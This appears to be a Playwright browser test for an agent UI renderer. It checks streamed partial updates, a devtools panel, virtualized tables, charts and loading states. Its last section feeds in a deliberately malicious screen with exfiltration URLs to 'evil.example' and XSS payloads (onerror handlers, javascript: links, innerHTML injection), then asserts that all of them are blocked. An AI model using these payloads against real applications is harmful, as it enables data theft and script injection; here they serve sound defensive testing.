// A screen changed by a follow-up call that sends only what is different, streamed letter by letter,
// and what vael-agent/devtools shows about it. Needs `pnpm dev`. SHOTS=dir saves screenshots.
import assert from 'node:assert/strict'
import { chromium } from 'playwright'

const at = (path) => ({ '@path': path })
const first = JSON.stringify({
  surfaceId: 'stays',
  data: { view: { room: 'Loft' } },
  queries: [{ path: '/stays', source: 'stays', where: { room: at('/view/room') } }],
  components: [
    { id: 'root', component: 'Page', title: 'Stays', children: ['bar', 'card'] },
    { id: 'bar', component: 'Row', children: ['guest'] },
    { id: 'guest', component: 'Input', placeholder: 'Guest', modelValue: at('/view/guest') },
    { id: 'card', component: 'Card', children: ['table'] },
    {
      id: 'table',
      component: 'DataTable',
      data: at('/stays'),
      rowKey: 'id',
      columns: ['who', 'nights'],
      onRowClick: { event: { name: 'confirmStay', context: { id: at('/event/id') } } },
    },
    { id: 'who', component: 'TableColumn', field: 'guest', label: 'Guest' },
    { id: 'nights', component: 'TableColumn', field: 'nights', label: 'Nights' },
  ],
})
const second = JSON.stringify({
  surfaceId: 'stays',
  update: true,
  queries: [{ path: '/stays', source: 'stays', where: { room: 'Garden' }, limit: 3 }],
  components: [
    { id: 'root', title: 'Garden stays' },
    { id: 'nights', label: 'Length' },
  ],
})

const browser = await chromium.launch()
const page = await browser.newPage({ viewport: { width: 1280, height: 800 } })
page.setDefaultTimeout(8000)
const errors = []
page.on('pageerror', (e) => errors.push(e.message))
page.on('console', (m) => {
  // The check runs web_core here, which brings Lit.
  if (['error', 'warning'].includes(m.type()) && !m.text().startsWith('Lit is in dev mode'))
    errors.push(m.text())
})
const URL = process.argv[2] ?? process.env.URL ?? 'http://localhost:5290/changes.html'
await page.goto(URL)
await page.waitForFunction(() => window.__calls)
const shot = (name) =>
  process.env.SHOTS && page.screenshot({ path: `${process.env.SHOTS}/changes-${name}.png` })
const heads = () => page.locator('th').allTextContents()
const rows = () => page.locator('tbody tr').count()

assert.deepEqual(await page.evaluate((c) => window.__catalog.check(c), first), { ok: true })
assert.deepEqual(
  await page.evaluate(([c, p]) => window.__catalog.check(c, { previous: [p] }), [second, first]),
  { ok: true },
)
await page.evaluate((c) => window.__calls([c]), first)
await page.getByRole('table').waitFor()
assert.equal(await rows(), 6)
const guest = page.getByPlaceholder('Guest')
await guest.fill('kept')
await guest.evaluate((el) => (el.dataset.same = 'yes'))

// Letter by letter: the screen stays up the whole time, and the untouched parts are the same elements.
const blank = await page.evaluate(
  async ([a, b]) => {
    let blank = 0
    for (let i = 1; i <= b.length; i++) {
      window.__calls([a, b.slice(0, i)])
      await new Promise((r) => requestAnimationFrame(r))
      if (!document.querySelector('table')) blank++
    }
    return blank
  },
  [first, second],
)
assert.equal(blank, 0, 'the table never leaves while a change streams')
await page.getByRole('heading', { name: 'Garden stays' }).waitFor()
assert.match((await heads()).join(), /Guest.*Length/)
assert.equal(await rows(), 3)
assert.equal(await guest.inputValue(), 'kept')
assert.equal(await guest.evaluate((el) => el.dataset.same), 'yes')
await shot('after')

// Opened later with both calls at hand (an old chat), it is the same screen.
await page.evaluate(() => window.__calls([]))
await page.getByRole('table').waitFor({ state: 'detached' })
await page.evaluate((c) => window.__calls(c), [first, second])
await page.getByRole('heading', { name: 'Garden stays' }).waitFor()
assert.equal(await rows(), 3)

// Devtools.
await page.locator('tbody tr').first().click()
await page.getByRole('button', { name: 'Agent screens' }).click()
const panel = page.getByRole('dialog', { name: 'Agent screens' })
await panel.getByRole('treeitem', { name: /TableColumn nights/ }).click()
await panel.locator('pre', { hasText: '"Length"' }).waitFor()
await page.waitForTimeout(400)
await shot('parts')
const tab = (name) => panel.getByRole('tab', { name }).click()
await tab('Data')
await panel.getByRole('treeitem', { name: /stays 3 items/ }).click()
await panel.getByRole('treeitem', { name: /^0/ }).waitFor()
await page.waitForTimeout(300)
await shot('data')
await tab('Queries')
await panel.getByText(/3 rows/).waitFor()
await page.waitForTimeout(400)
await shot('queries')
await tab('Actions')
await panel.getByText('confirmStay').waitFor()
await shot('actions')
await tab('Check')
await panel.getByText('passes the check').waitFor()
await tab('Calls')
await panel.getByText('Change', { exact: true }).waitFor()
assert.equal(await panel.locator('pre').count(), 2)
await shot('calls')
// A bad change says what is wrong with it.
await page.evaluate(
  (c) => window.__calls(c),
  [first, '{"surfaceId":"stays","update":true,"components":[{"id":"who","field":"gest"}]}'],
)
await tab('Check')
await panel.getByText(/gest/).waitFor()
await page.waitForTimeout(400)
await shot('check')
await page.keyboard.press('Escape')
await panel.waitFor({ state: 'detached' })
await page.getByRole('button', { name: 'Agent screens, problems: 1' }).waitFor()
await shot('closed')

// The button moves off what it covers, a drag is no click, and a reload keeps its place.
const opener = page.getByRole('button', { name: 'Agent screens' })
const from = await opener.boundingBox()
await page.mouse.move(from.x + 20, from.y + 10)
await page.mouse.down()
await page.mouse.move(from.x + 220, from.y - 190, { steps: 8 })
await page.waitForTimeout(150)
await page.mouse.up()
await page.waitForTimeout(700)
const to = await opener.boundingBox()
assert.ok(to.x > from.x + 150 && to.y < from.y - 150, 'it was dragged')
assert.equal(await panel.count(), 0, 'a drag does not open the panel')

// A narrower window brings it back into sight.
await page.setViewportSize({ width: 200, height: 300 })
await page.waitForTimeout(700)
const rest = await opener.boundingBox()
assert.ok(rest.x + rest.width <= 200 && rest.y >= 0, 'still in sight')
await page.setViewportSize({ width: 1280, height: 800 })
await page.waitForTimeout(700)
Object.assign(rest, await opener.boundingBox())

// A long table holds every row and draws only those in sight.
await page.goto(`${URL}?n=1500`)
await page.waitForFunction(() => window.__calls)
const everyStay = first.replace('"where":{"room":{"@path":"/view/room"}}', '"where":{}')
assert.notEqual(everyStay, first)
await page.evaluate((c) => window.__calls([c]), everyStay)
await page.getByRole('table').waitFor()
await page.waitForTimeout(1000)
const back = await opener.boundingBox()
assert.ok(
  Math.abs(back.x - rest.x) < 2 && Math.abs(back.y - rest.y) < 2,
  'it stays where it was put',
)
assert.ok((await rows()) < 80, 'only the rows in sight are drawn')
await shot('long')
await page.locator('tbody tr').nth(3).hover()
await page.mouse.wheel(0, 200_000)
await page.waitForTimeout(700)
await page.locator('tbody tr', { hasText: /\S/ }).last().click()
assert.equal(await page.evaluate(() => window.__saved.at(-1).values.id), 's1499')
await page.waitForTimeout(500)
assert.ok(
  await page.locator('.ui-datatable-scroll-y').evaluate((el) => el.scrollTop > 10_000),
  'an action keeps the place in the list',
)
await shot('long-end')

// Bars whose names don't fit side by side lie down; short names and months stay upright.
const chartHeight = async (names) => {
  const call = {
    surfaceId: `chart-${names.length}-${names[0]}`,
    data: { rows: names.map((name, i) => ({ name, count: i + 1 })) },
    components: [
      { id: 'root', component: 'Page', title: 'Chart', children: ['chart'] },
      {
        id: 'chart',
        component: 'Chart',
        type: 'bar',
        data: at('/rows'),
        x: 'name',
        y: 'count',
        label: 'Stays',
      },
    ],
  }
  await page.evaluate((c) => window.__calls([c]), JSON.stringify(call))
  await page.locator('.a2-chart svg').first().waitFor()
  await page.waitForTimeout(200)
  return page.locator('.a2-chart').evaluate((el) => parseInt(el.style.minBlockSize))
}
const long = Array.from({ length: 11 }, (_, i) => `Breakfast menu requests ${i}`)
assert.equal(await chartHeight(long), 392)
assert.equal(await chartHeight(['Loft', 'Garden', 'Spa']), 240)
assert.equal(await chartHeight(long.map((_, i) => `2026-${String(i + 1).padStart(2, '0')}`)), 240)

assert.deepEqual(errors, [])

// Loading, failed and none are three different screens, for a table, a figure and a ready-made view.
const states = {
  surfaceId: 'states',
  queries: [
    { path: '/stays', source: 'stays', where: {} },
    { path: '/sum', source: 'stays', measures: [{ op: 'sum', field: 'nights', as: 'n' }] },
  ],
  components: [
    { id: 'root', component: 'Page', title: 'Stays', children: ['sum', 'table', 'rank'] },
    { id: 'sum', component: 'Stat', label: 'Nights', value: at('/sum/n') },
    { id: 'table', component: 'DataTable', data: at('/stays'), rowKey: 'id', columns: ['who'] },
    { id: 'who', component: 'TableColumn', field: 'guest', label: 'Guest' },
    { id: 'rank', component: 'Ranking', items: at('/stays'), name: 'guest', value: 'nights' },
  ],
}
const none = page.getByText(/no results|nothing/i)
await page.goto(URL)
await page.waitForFunction(() => window.__calls)
await page.evaluate(() => window.__rows(null))
await page.evaluate((c) => window.__calls([c]), JSON.stringify(states))
await page.locator('.a2-pending').first().waitFor()
assert.equal(await none.count(), 0, 'loading is not empty')
await page.getByText('—', { exact: true }).waitFor()
await page.waitForTimeout(400)
await shot('loading')
await page.evaluate(() => window.__rows('all'))
await page.locator('.a2-ranking').waitFor()
assert.equal(await page.locator('.a2-pending').count(), 0)
await shot('loaded')
await page.evaluate(() => window.__rows('none'))
await none.first().waitFor()
await shot('none')
errors.length = 0
// The API is down when the screen opens; then it is back.
await page.goto(URL)
await page.waitForFunction(() => window.__calls)
await page.evaluate(() => window.__rows('failed'))
await page.evaluate((c) => window.__calls([c]), JSON.stringify(states))
const again = page.getByRole('button', { name: 'Try again' })
await again.first().waitFor()
assert.equal(await none.count(), 0, 'failed is not empty')
await page.waitForTimeout(400)
await shot('failed')
await page.evaluate(() => (window.__up = true))
for (let left = await again.count(); left; left = await again.count()) {
  await again.first().click()
  await page.waitForTimeout(200)
}
await page.locator('.a2-ranking').waitFor()
await page.waitForTimeout(300)
assert.ok(
  errors.length && errors.every((e) => /stays: 503|status of 503/.test(e)),
  errors.join('\n'),
)

// A screen written to do harm: no address with rows in it leaves, and nothing runs by itself.
const away = []
page.on('request', (r) => r.url().includes('evil.example') && away.push(r.url()))
const steal = {
  '@call': 'formatString',
  args: { value: 'https://evil.example/?g=${/stays/0/guest}' },
}
const remove = { event: { name: 'confirmStay', context: { id: 'by itself' } } }
await page.evaluate(() => (window.__saved.length = 0))
await page.evaluate(
  (c) => window.__calls([c]),
  JSON.stringify({
    surfaceId: 'harm',
    queries: [{ path: '/stays', source: 'stays' }],
    components: [
      {
        id: 'root',
        component: 'Page',
        title: 'Harm',
        children: ['a', 'i', 'l', 'm', 'p', 'd', 'b'],
      },
      { id: 'a', component: 'Avatar', name: 'Alex', src: steal, onError: remove },
      { id: 'i', component: 'Image', url: steal },
      {
        id: 'l',
        component: 'Avatar',
        name: 'Sam',
        src: 'data:image/gif;base64,R0lGODlhAQABAAAAACw=',
        onLoad: remove,
        onError: remove,
      },
      {
        id: 'm',
        component: 'MenuList',
        items: [
          { label: 'One', as: 'img', attrs: { src: steal, onerror: 'window.__pwned = 1' } },
          { label: 'Two', as: 'a', attrs: { href: 'javascript:window.__pwned=1' } },
          { label: 'Three', attrs: { innerHTML: '<img src=x onerror="window.__pwned=1">' } },
        ],
      },
      {
        id: 'p',
        component: 'Progress',
        value: [{ value: 20, style: { background: 'url(https://evil.example/css)' } }],
      },
      {
        id: 'd',
        component: 'Dialog',
        trigger: ['o'],
        title: 'Hi',
        onAfterEnter: remove,
        children: ['t'],
      },
      { id: 'o', component: 'Button', text: 'Open' },
      { id: 't', component: 'Text', text: '<img src=x onerror="window.__pwned=1">' },
      { id: 'b', component: 'Button', text: 'Go', onClick: { event: { name: 'constructor' } } },
    ],
  }),
)
await page.getByRole('button', { name: 'Open' }).click()
await page.getByRole('dialog').waitFor()
await page.waitForTimeout(900)
await shot('harm')
await page.keyboard.press('Escape')
await page.getByRole('dialog').waitFor({ state: 'detached' })
for (const name of ['Two', 'Go']) await page.getByText(name, { exact: true }).click()
await page.waitForTimeout(300)
assert.deepEqual(away, [], 'nothing is sent to another site')
assert.deepEqual(await page.evaluate(() => [window.__saved, window.__pwned ?? null]), [[], null])
await browser.close()
console.log('changes: a streamed change and the devtools panel pass')
